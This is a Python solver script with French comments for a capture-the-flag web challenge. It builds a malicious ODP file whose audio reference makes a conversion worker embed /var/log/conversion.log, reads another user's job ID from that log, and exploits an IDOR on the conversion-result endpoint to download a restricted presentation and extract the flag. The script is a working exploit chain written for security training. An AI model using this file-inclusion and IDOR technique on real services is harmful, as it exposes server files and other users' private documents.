#!/usr/bin/env python3
"""Sing the Access (id 68) — solveur.

1. Connexion avec le compte demo affiche sur /session.
2. Upload d'un ODP contenant une reference audio absolue /var/log/conversion.log.
   Le worker de conversion resout les references sous /srv/worker et embarque
   le fichier dans le PPTX de sortie (diagnostics/artefact).
3. On lit le log du worker pour recuperer le job de Sarah Meziane sur le deck
   restreint bureau-closed-session.odp.
4. GET /api/conversions/<job_id>/result ne verifie que workspace_id (pas le
   demandeur) : IDOR qui telecharge le PPTX converti du deck restreint, dont la
   slide 6 contient le flag (Copy watermark).
"""
import io, json, re, sys, time, zipfile
import requests, urllib3
urllib3.disable_warnings()

BASE = sys.argv[1] if len(sys.argv) > 1 else "https://id2a1si6sh37n8k4wvhlem-web-sing-the-access.instances.bsides.shellmates.club"
MIMETYPE = "application/vnd.oasis.opendocument.presentation"

def make_odp(refs, title="log probe"):
    ns = ('xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
          'xmlns:draw="urn:oasis:names:tc:opendocument:xmlns:drawing:1.0" '
          'xmlns:presentation="urn:oasis:names:tc:opendocument:xmlns:presentation:1.0" '
          'xmlns:anim="urn:oasis:names:tc:opendocument:xmlns:animation:1.0" '
          'xmlns:smil="urn:oasis:names:tc:opendocument:xmlns:smil-compatible:1.0" '
          'xmlns:xlink="http://www.w3.org/1999/xlink" '
          'xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0"')
    refs_xml = "".join(
        f'<anim:par smil:begin="indefinite"><anim:audio xlink:href="{r}" xlink:type="simple" '
        f'xlink:show="embed" xlink:actuate="onLoad" anim:audio-level="1"/></anim:par>' for r in refs)
    content = f'''<?xml version="1.0" encoding="UTF-8"?>
<office:document-content {ns} office:version="1.3"><office:body><office:presentation>
<draw:page draw:name="page1"><draw:frame presentation:class="title"><draw:text-box><text:p>{title}</text:p></draw:text-box></draw:frame>
<anim:par presentation:node-type="timing-root"><anim:seq presentation:node-type="main-sequence">{refs_xml}</anim:seq></anim:par>
</draw:page></office:presentation></office:body></office:document-content>'''
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr(zipfile.ZipInfo("mimetype"), MIMETYPE, compress_type=zipfile.ZIP_STORED)
        z.writestr("content.xml", content)
    return buf.getvalue()

def req(s, method, path, **kw):
    for i in range(15):
        try:
            return s.request(method, BASE + path, timeout=20, **kw)
        except Exception:
            time.sleep(0.3 * (i + 1))
    raise RuntimeError("network error")

s = requests.Session(); s.verify = False; s.headers.update({"Connection": "close"})
req(s, "GET", "/session")
r = req(s, "POST", "/session", data={"email": "yacine.b@shellmates.club", "password": "ghostwriter"}, allow_redirects=False)
print("[*] login:", r.status_code, r.headers.get("Location"))

r = req(s, "POST", "/api/documents", files={"file": ("log-probe.odp", make_odp(["/var/log/conversion.log"]), MIMETYPE)})
print("[*] upload:", r.status_code, r.text[:200])
doc_id = r.json()["id"]

r = req(s, "POST", "/api/conversions", json={"document_id": doc_id, "target_format": "pptx"})
print("[*] conversion:", r.status_code, r.text[:200])
job_id = r.json()["id"]
for _ in range(100):
    j = req(s, "GET", f"/api/conversions/{job_id}").json()
    if j["status"] in ("succeeded", "failed"):
        break
    time.sleep(0.2)
print("[*] job:", j["status"], j.get("error"))
assert j["status"] == "succeeded", j

art_id = j["artifacts"][-1]["id"]
data = req(s, "GET", f"/api/artifacts/{art_id}/content").content
z = zipfile.ZipFile(io.BytesIO(data))
log = z.read(next(n for n in z.namelist() if n.endswith("conversion.log"))).decode("utf-8", "replace")
print("---- worker log ----")
print(log)
m = re.findall(r"job=(job_[a-z0-9]+) claimed requester=s\.meziane@shellmates\.club source=bureau-closed-session\.odp", log)
assert m, "job de Sarah introuvable dans le log"
sarah_job = m[-1]
print("[*] IDOR sur le job de Sarah:", sarah_job)
rr = req(s, "GET", f"/api/conversions/{sarah_job}/result")
print("[*] result:", rr.status_code, len(rr.content))
z2 = zipfile.ZipFile(io.BytesIO(rr.content))
allxml = b"".join(z2.read(n) for n in z2.namelist() if n.endswith(".xml"))
flag = re.search(rb"shellmates\{[^}]+\}", allxml)
print("[+] FLAG:", flag.group(0).decode() if flag else "introuvable")
